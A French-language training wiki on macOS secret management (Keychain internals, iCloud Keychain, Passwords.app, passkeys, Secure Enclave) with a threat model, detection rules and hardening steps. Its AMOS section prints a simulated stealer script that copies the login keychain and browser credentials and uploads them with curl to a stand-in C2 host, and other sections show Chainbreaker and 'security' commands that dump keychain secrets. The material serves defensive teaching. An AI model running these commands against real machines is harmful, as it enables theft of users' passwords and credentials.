# Wiki — Gestion des mots de passe sur macOS : Architecture, Sécurité et Attaques

> Niveau : Jedha Fullstack / GRC + Technique | Angle : Défensif + Offensif | Dernière mise à jour : Juin 2026

---

## Table des matières

1. [Vue d'ensemble de la chaîne de gestion des secrets](#1-vue-densemble)
2. [Keychain : architecture interne](#2-keychain--architecture-interne)
   - 2.1 Structure des fichiers et bases SQLite
   - 2.2 Modèle de chiffrement par item
   - 2.3 ACL et contrôle d'accès
   - 2.4 Manipulation via CLI
3. [iCloud Keychain : synchronisation chiffrée de bout en bout](#3-icloud-keychain)
4. [Passwords.app (macOS Sequoia 15+)](#4-passwordsapp)
   - 4.1 Fonctionnalités et architecture
   - 4.2 Passkeys : remplacement des mots de passe
   - 4.3 Alerte de compromission (HIBP)
5. [Secure Enclave : racine matérielle de confiance](#5-secure-enclave)
6. [Threat Model : attaques sur la gestion des mots de passe](#6-threat-model)
   - 6.1 Infostealer AMOS (Atomic macOS Stealer)
   - 6.2 Chainbreaker : extraction offline
   - 6.3 CVE-2025-24204 : gcore entitlement leak
   - 6.4 Key Redefinition Attack (CVE-2025-31191)
   - 6.5 Sapphire Sleet : exfiltration APT du Keychain
   - 6.6 Vulnérabilité extension navigateur (DEF CON 33, 2025)
7. [Détection et hardening](#7-détection-et-hardening)
8. [Matrice GRC](#8-matrice-grc)
9. [Références](#9-références)

---

## 1. Vue d'ensemble

Je documente ici l'intégralité de la pile de gestion des secrets sur macOS, du stockage bas niveau jusqu'à l'interface utilisateur. macOS gère les credentials via trois couches superposées :

```
┌──────────────────────────────────────────────────┐
│              Passwords.app (UI)                  │  ← macOS 15+ (frontend)
├──────────────────────────────────────────────────┤
│              iCloud Keychain                     │  ← Synchronisation E2E
├──────────────────────────────────────────────────┤
│         Login / System Keychain (SQLite)         │  ← Stockage local chiffré
├──────────────────────────────────────────────────┤
│           Secure Enclave (matériel)              │  ← Racine de confiance
└──────────────────────────────────────────────────┘
```

Chaque couche a un périmètre distinct. Compromettre la couche UI n'équivaut pas à compromettre le Secure Enclave. C'est le modèle de défense en profondeur d'Apple appliqué à la gestion des secrets.

---

## 2. Keychain : architecture interne

### 2.1 Structure des fichiers et bases SQLite

Le Keychain est implémenté comme un ensemble de fichiers SQLite. Chaque fichier sert un périmètre différent : personnel, système ou session.

| Fichier | Chemin | Périmètre |
|--|--|--|
| Login Keychain | `~/Library/Keychains/login.keychain-db` | Secrets personnels de l'utilisateur courant |
| System Keychain | `/Library/Keychains/System.keychain` | Secrets partagés système (certificats, Wi-Fi enterprise) |
| Local Items Keychain | `~/Library/Keychains/` (opaque, lié au Secure Enclave) | Secrets liés au matériel, non exportables |
| iCloud Keychain | Synchronisé via CloudKit | Secrets synchronisés multi-appareils |

Le Keychain est introduit en 1999 et reste un composant central du framework de sécurité Apple. Il assure le stockage centralisé et sécurisé de tous types de secrets : certificats, clés de chiffrement, mots de passe et credentials. L'accès est protégé par un mot de passe maître. Chaque fichier peut disposer de sa propre clé de protection. Par défaut, seuls le propriétaire du Keychain et les administrateurs ont accès à ces fichiers. Les fichiers sont chiffrés avec AES-256-GCM.

### 2.2 Modèle de chiffrement par item

Le chiffrement ne s'applique pas au fichier SQLite dans son ensemble. Il est **par item**, avec une hiérarchie de clés :

```
Mot de passe de session utilisateur
          ↓ PBKDF2 (dérivation)
      Class Key (clé de classe)
          ↓ wrapping
    Per-item Key (clé par item)
          ↓ AES-256-GCM
   Contenu de l'item (secret réel)
```

Les items du Keychain sont chiffrés avec des clés par item, qui sont elles-mêmes enveloppées par une class key protégée par le mot de passe de connexion de l'utilisateur.

Cette architecture signifie que si le fichier `.keychain-db` est exfiltré mais que le mot de passe de session est inconnu, les données restent chiffrées. En revanche, si l'attaquant obtient le mot de passe de session, le déchiffrement offline est possible.

### 2.3 ACL et contrôle d'accès

Chaque item du Keychain possède une liste de contrôle d'accès (ACL) qui définit :

- Quelles apps peuvent lire l'item sans dialog de confirmation
- Si une confirmation utilisateur est requise
- Si l'item est exportable

```
Item Keychain : mot de passe GitHub
  ACL :
    - com.apple.Safari     → ALLOW (sans dialog)
    - com.jetbrains.idea   → ALLOW WITH CONFIRM
    - *                    → DENY
```

Si une app non listée tente d'accéder à l'item, macOS affiche un dialog "X souhaite utiliser vos informations confidentielles stockées dans le trousseau". Un attaquant avec accès local peut tenter de passer pour une app autorisée.

### 2.4 Manipulation via CLI

```bash
# Lister tous les Keychains actifs
security list-keychains

# Rechercher un mot de passe spécifique (-w retourne la valeur brute)
security find-internet-password -s "github.com" -w
security find-generic-password -s "nom_du_secret" -w

# Dump complet du login Keychain (déclenche des dialogs item par item)
security dump-keychain -d ~/Library/Keychains/login.keychain-db

# Lister les certificats
security find-certificate -a -p > all_certs.pem

# Verrouiller manuellement un Keychain
security lock-keychain login.keychain-db

# Définir un délai de verrouillage automatique (en secondes)
security set-keychain-settings -t 300 -l login.keychain-db
```

**Observation sécurité :** les outils natifs macOS comme l'application Keychain Access ou la commande `/usr/bin/security` peuvent être détournés à des fins malveillantes si le système est déjà compromis. Les défenseurs doivent logger les événements de création de processus incluant `security dump-keychain` ou `security list-keychains`.

---

## 3. iCloud Keychain

iCloud Keychain permet la synchronisation chiffrée de bout en bout des secrets entre tous les appareils Apple d'un compte. Apple ne peut techniquement pas déchiffrer le contenu.

**Mécanisme de synchronisation :**

```
Appareil A (Mac)
  → Chiffrement local avec clé dérivée du Secure Enclave
  → Upload vers CloudKit (Apple)
                              ↓
                    Stockage chiffré (Apple ne déchiffre pas)
                              ↓
  → Download sur Appareil B (iPhone)
  → Déchiffrement local avec clé du Secure Enclave de l'appareil B
```

**Advanced Data Protection (ADP) :** depuis macOS 13.1, l'utilisateur peut activer ADP pour étendre le chiffrement E2E à l'ensemble des données iCloud. Sans ADP, certaines catégories de données (photos, sauvegardes iCloud) sont accessibles à Apple en cas de demande légale. Avec ADP, seule une clé de récupération détenue par l'utilisateur permet le déchiffrement.

```bash
# Vérifier le statut d'Advanced Data Protection
# (visible dans Réglages Système → identifiant Apple → iCloud → ADP)
```

**Implications légales :** en février 2025, le Royaume-Uni a exigé d'Apple l'accès aux données client via l'Investigatory Powers Act de 2016. Apple a désactivé Advanced Data Protection pour les utilisateurs britanniques plutôt que de créer une backdoor, ce qui a alimenté un débat majeur sur la souveraineté des données et le chiffrement E2E.

---

## 4. Passwords.app

### 4.1 Fonctionnalités et architecture

Apple a introduit une application Passwords dédiée avec macOS Sequoia et iOS 18 en septembre 2024, offrant à iCloud Keychain une interface plus soignée et la rapprochant des gestionnaires tiers.

Passwords repose sur les fondations du Keychain, le système de gestion des mots de passe de macOS introduit il y a 25 ans. L'application centralise l'accès aux credentials : logins web, mots de passe Wi-Fi et codes de vérification en deux étapes.

**Architecture technique de Passwords.app :**

```
Passwords.app (UI process, sandboxé)
      ↓ XPC
  securityd (daemon Keychain)
      ↓
  login.keychain-db / iCloud Keychain
      ↓ (pour les clés matérielles)
  Secure Enclave
```

L'app elle-même n'a pas d'accès direct aux secrets. Elle passe par `securityd` via XPC, ce qui maintient l'isolation entre le frontend et le stockage.

Passwords.app prend en charge à la fois les mots de passe et les passkeys, et intègre une fonctionnalité de type "Authenticateur" pour générer des codes de vérification. Un panneau de sécurité propose des recommandations sur les mots de passe faibles, compromis et réutilisés.

### 4.2 Passkeys : remplacement des mots de passe

Les passkeys sont des paires de clés asymétriques FIDO2/WebAuthn :

```
Enregistrement :
  Secure Enclave génère paire de clés (EC P-256)
  Clé privée → reste dans le Secure Enclave (non exportable)
  Clé publique → envoyée au service web

Authentification :
  Service envoie un "challenge" (nonce aléatoire)
  Secure Enclave signe le challenge avec la clé privée
  (déclenchement biométrique Touch ID / Face ID requis)
  Signature → envoyée au service
  Service vérifie avec la clé publique → authentification réussie
```

**Ce que les passkeys éliminent comme surface d'attaque :**

| Attaque éliminée | Pourquoi |
|--|--|
| Phishing de mot de passe | Aucun secret transmissible, la clé privée ne quitte jamais l'appareil |
| Credential stuffing | Chaque passkey est unique par service, aucun mot de passe réutilisable |
| Brute force | Pas de mot de passe à deviner |
| Interception réseau | Seule une signature est transmise, non réutilisable |
| Keylogging | Aucun caractère tapé au clavier |

### 4.3 Alerte de compromission (HIBP)

Passwords.app intègre une vérification des mots de passe contre Have I Been Pwned (HIBP) en utilisant le protocole **k-anonymat** :

```
1. Hash SHA-1 du mot de passe
2. Envoi des 5 premiers caractères du hash à l'API HIBP
3. HIBP retourne tous les hashes commençant par ces 5 caractères
4. Comparaison locale des suffixes
5. Résultat : compromis ou non
→ Apple ne transmet jamais le mot de passe en clair, ni même le hash complet
```

---

## 5. Secure Enclave

Lors de l'enrôlement, le Secure Enclave traite, chiffre et stocke les données biométriques. Lors de l'authentification, il compare les données entrantes avec les templates stockés pour déterminer si l'appareil doit être déverrouillé.

Pour la gestion des secrets, le Secure Enclave assure :

| Rôle | Mécanisme |
|--|--|
| Dérivation de la clé FileVault | UID unique par appareil gravé à la fabrication |
| Protection des passkeys | La clé privée est générée et stocke dans le Secure Enclave, inaccessible au CPU principal |
| Déchiffrement du Login Keychain | La class key peut être liée au Secure Enclave (`kSecAttrTokenIDSecureEnclave`) |
| Biométrie Touch ID / Face ID | Templates jamais exposés hors du coprocesseur |

**Conséquence directe sur l'attaque :** un attaquant avec un accès root complet au système ne peut pas extraire les clés privées des passkeys ou les secrets liés au Secure Enclave. La seule voie est une attaque physique sur le silicium, hors de portée de la quasi-totalité des threat actors.

---

## 6. Threat Model : attaques sur la gestion des mots de passe

### 6.1 Infostealer AMOS — Atomic macOS Stealer

AMOS (Atomic macOS Stealer), observé depuis 2023, est capable d'exfiltrer une large gamme d'informations sensibles incluant les mots de passe Keychain, les cookies, les données de navigateur et les portefeuilles de cryptomonnaies. Initialement distribué sur Telegram en mode Malware-as-a-Service (MaaS), il a connu une recrudescence significative en juin 2025, impactant des clients dans 24 pays.

**Chaîne d'infection AMOS :**

```
Fausse app signée (certificat développeur valide)
  → Contourne Gatekeeper (app notarisée ou signée)
  → Exécution en user space
  → Prompt osascript pour capturer le mot de passe de session
  → Déchiffrement du login.keychain-db avec le mot de passe obtenu
  → Exfiltration du fichier keychain-db + données navigateur
```

**Payload d'exfiltration typique AMOS :**

```bash
# Simulation du comportement AMOS (à titre éducatif)
# Copie des fichiers ciblés
cp ~/Library/Keychains/login.keychain-db /tmp/exfil/
cp -r ~/Library/Application\ Support/Google/Chrome/Default/Login\ Data /tmp/exfil/
cp -r ~/Library/Application\ Support/BraveSoftware/ /tmp/exfil/
# Chiffrement et upload C2
tar czf /tmp/payload.tar.gz /tmp/exfil/
curl -X POST https://c2.malware.tld/upload -F "data=@/tmp/payload.tar.gz"
```

### 6.2 Chainbreaker : extraction offline

Des outils spécialisés comme Chainbreaker sont conçus pour extraire les données des fichiers Keychain. Avec l'accès au fichier et à son mot de passe, Chainbreaker permet une analyse locale et un déchiffrement complet des données sans être lié à l'appareil de la victime.

```bash
# Utilisation de Chainbreaker (outil offensif de référence)
git clone https://github.com/n0fate/chainbreaker
python -m chainbreaker -pa <mot_de_passe_session> login.keychain-db -o output/

# Résultat : dump de tous les items en clair
# → logins web, mots de passe Wi-Fi, clés privées, secure notes
```

**Prérequis pour Chainbreaker :**
1. Accès au fichier `login.keychain-db` (obtenu par exfiltration ou accès physique)
2. Le mot de passe de session de l'utilisateur (obtenu par phishing, keylogger, ou prompt social engineering)

Sans le mot de passe de session, le fichier reste chiffré. C'est le maillon faible qui détermine la solidité de l'ensemble de la chaîne.

### 6.3 CVE-2025-24204 — gcore entitlement leak

Un chercheur a divulgué une vulnérabilité (CVE-2025-24204) qui permettait à un attaquant de lire la mémoire de n'importe quel processus, même avec SIP activé. Le problème provient du fait qu'Apple avait accordé par erreur à l'utilitaire `/usr/bin/gcore` l'entitlement `com.apple.system-task-ports.read` dans macOS 15.0 Sequoia. Apple a retiré cet entitlement dans macOS 15.3.

La vulnérabilité compromettait en pratique plusieurs des défenses les plus critiques d'Apple : elle exposait les clés de chiffrement du Keychain, contournait les restrictions TCC, et permettait le déchiffrement d'apps iOS tournant sur Mac Apple Silicon. La détection était possible via l'Endpoint Security Framework en surveillant les appels suspects à `task_read_for_pid`.

**Chaîne d'exploitation :**

```
Accès local utilisateur standard
  → Exécution de gcore (binaire système légitime)
  → Lecture mémoire du processus securityd (contient les clés Keychain déchiffrées)
  → Extraction des secrets en clair depuis la mémoire
  → Aucun dialog utilisateur déclenché
```

**Remédiation :** mise à jour vers macOS 15.3 minimum.

### 6.4 Key Redefinition Attack — CVE-2025-31191

Cette vulnérabilité, liée à une sandbox escape, exploite la façon dont les items Keychain peuvent être redéfinis. Si un item Keychain possède une ACL large ou une clé de protection avec une liste d'applications étendue, un attaquant peut substituer sa propre valeur pour l'item, amenant une app légitime à utiliser des données contrôlées par l'attaquant.

Ce type d'attaque est particulièrement utile pour les scénarios de **lateral movement** : au lieu d'extraire directement les secrets, l'attaquant manipule les données que les apps légitimes vont consommer (tokens API, clés de chiffrement).

### 6.5 Sapphire Sleet — Exfiltration APT du Keychain

La campagne Sapphire Sleet cible neuf extensions de portefeuilles cryptographiques spécifiques ainsi que Bitwarden, et exfiltre les données de connexion du navigateur, les cookies et les bases de données Keychain. Bien que le Keychain soit chiffré, Sapphire Sleet capture le mot de passe de l'utilisateur plus tôt dans la chaîne d'attaque, ce qui permet le déchiffrement offline des secrets après exfiltration.

**Tactique DPRK typique :**

```
Fausse offre d'emploi LinkedIn
  → Réunion Zoom avec "exercice technique"
  → Installation d'un package npm malveillant
  → Capture du mot de passe via prompt osascript
  → Exfiltration keychain-db + Application Support crypto wallets
  → Déchiffrement offline sur infrastructure DPRK
```

### 6.6 Vulnérabilité extension navigateur — DEF CON 33 (août 2025)

Le chercheur Marek Tóth a présenté à DEF CON 33 (août 2025) une vulnérabilité dans les extensions de navigateur de plusieurs gestionnaires de mots de passe, incluant iCloud Passwords. Dans leur configuration par défaut, ces extensions étaient exposées à des attaques par des pages web malveillantes.

**Mécanisme de l'attaque :**

```
Page web malveillante
  → Injection dans le contexte de l'extension navigateur
  → Accès aux credentials autofillés depuis l'extension
  → Exfiltration avant soumission du formulaire
```

**Surface exposée :** uniquement les mots de passe que l'extension est en train d'autofiller, pas l'ensemble du Keychain. Mais cela suffit pour capturer les credentials des sites visités.

---

## 7. Détection et hardening

### Détection — signaux à monitorer

```bash
# 1. Surveillance des appels à security CLI (LOLBin keychain)
log stream --predicate 'process == "security"' --level debug

# 2. LaunchAgents suspects (persistence post-compromise)
ls -la ~/Library/LaunchAgents/
ls -la /Library/LaunchAgents/
ls -la /Library/LaunchDaemons/

# 3. Processus accédant au Keychain (via ESF ou outil tiers)
# → TaskExplorer (Objective-See) : visualisation des appels Keychain par processus

# 4. Connexions réseau sortantes suspectes post-dump
lsof -i -n -P | grep -v apple | grep ESTABLISHED

# 5. Fichier keychain-db accédé en dehors de securityd
# → Utiliser Endpoint Security Framework pour monitorer open() sur *.keychain-db
```

**Règle de détection ESF (pseudo-code) :**

```swift
// Monitorer les accès au fichier login.keychain-db
// par des processus autres que securityd et Passwords.app
client.subscribe([.open]) { message in
    if message.event.open.file.path.contains("login.keychain-db") {
        let pid = message.process.auditToken.pid
        if pid != securitydPID && pid != passwordsAppPID {
            alert("Accès suspect au Keychain par PID \(pid)")
        }
    }
}
```

### Hardening recommandé

```bash
# 1. Activer Advanced Data Protection (iCloud Keychain E2E)
# → Réglages Système → Apple ID → iCloud → Advanced Data Protection → Activer

# 2. Verrouillage automatique du Keychain après inactivité
security set-keychain-settings -t 300 -l ~/Library/Keychains/login.keychain-db
# (300 secondes = 5 minutes)

# 3. Vérifier que FileVault est actif (protection du keychain-db au repos)
fdesetup status

# 4. Auditer les apps avec accès Keychain sensible
# → Préférences Système → Confidentialité → aucun panneau direct
# → Utiliser KnockKnock (Objective-See) pour l'inventaire

# 5. Désactiver la synchronisation iCloud Keychain si non nécessaire
# (réduit la surface d'attaque cloud)
# → Réglages Système → Apple ID → iCloud → Mots de passe et trousseau → Désactiver

# 6. Activer Touch ID pour déverrouiller le Keychain
# (ajoute un facteur biométrique sur le Secure Enclave)

# 7. Ne jamais sauvegarder login.keychain-db dans un backup non chiffré
# → Time Machine : toujours chiffré
# → Exclure ~/Library/Keychains/ des backups cloud tiers non chiffrés
```

### Vérification de l'intégrité des extensions navigateur

```bash
# Lister les extensions Safari
defaults read ~/Library/Safari/Extensions/Extensions.plist

# Pour Chrome/Brave/Edge : vérifier les extensions installées
ls ~/Library/Application\ Support/Google/Chrome/Default/Extensions/

# Signal d'alerte : extension avec permissions "tabs", "webRequest", "storage"
# et provenance hors Chrome Web Store officiel
```

---

## 8. Matrice GRC

| Contrôle | Mécanisme macOS | Standard | Statut par défaut | Action recommandée |
|--|--|--|--|--|
| Chiffrement des secrets au repos | AES-256-GCM par item (Keychain) | ISO 27001 A.10 | Actif | Vérifier FileVault actif |
| Chiffrement E2E synchronisation | iCloud Keychain + ADP | ISO 27001 A.10 | Partiel (ADP optionnel) | Activer ADP |
| Authentification forte | Passkeys (FIDO2) + Touch ID | NIST SP 800-63B AAL2 | Disponible | Migrer vers passkeys |
| Isolation du gestionnaire de secrets | Sandbox + XPC (Passwords.app) | CIS Control 4 | Actif | Maintenir à jour |
| Détection d'exfiltration | ESF + logs `security` CLI | ISO 27001 A.12 | Non configuré par défaut | Déployer EDR (Jamf Protect, CrowdStrike) |
| Alerte de compromission | HIBP k-anonymat (Passwords.app) | NIST SP 800-63B | Actif (macOS 15+) | Traiter les alertes |
| Verrouillage temporisé Keychain | `set-keychain-settings -t` | CIS macOS Benchmark | Non configuré | Configurer ≤ 5 min |
| Protection physique des secrets | Secure Enclave (UID matériel) | NIST SP 800-147 | Actif (T2/M-series) | Non configurable |

---

## 9. Références

- [Apple Platform Security Guide — Keychain Data Protection](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [Help Net Security — CVE-2025-24204 (gcore entitlement leak)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [Microsoft Security Blog — Sapphire Sleet macOS campaign (avril 2026)](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)
- [Darktrace — Atomic Stealer AMOS 2025](https://www.darktrace.com/blog/atomic-stealer-darktraces-investigation-of-a-growing-macos-threat)
- [Securelist — How attackers adapt to built-in macOS protection](https://securelist.com/macos-security-and-typical-attacks/117367/)
- [GitHub jbo — macOS Key Redefinition Attacks (CVE-2025-31191)](https://github.com/yo-yo-yo-jbo/macos_key_redefinition/)
- [Objective-See — KnockKnock, TaskExplorer, LuLu](https://objective-see.org/tools.html)
- [n0fate — Chainbreaker (outil forensic Keychain)](https://github.com/n0fate/chainbreaker)
- [FIDO Alliance — Passkeys specification](https://fidoalliance.org/passkeys/)
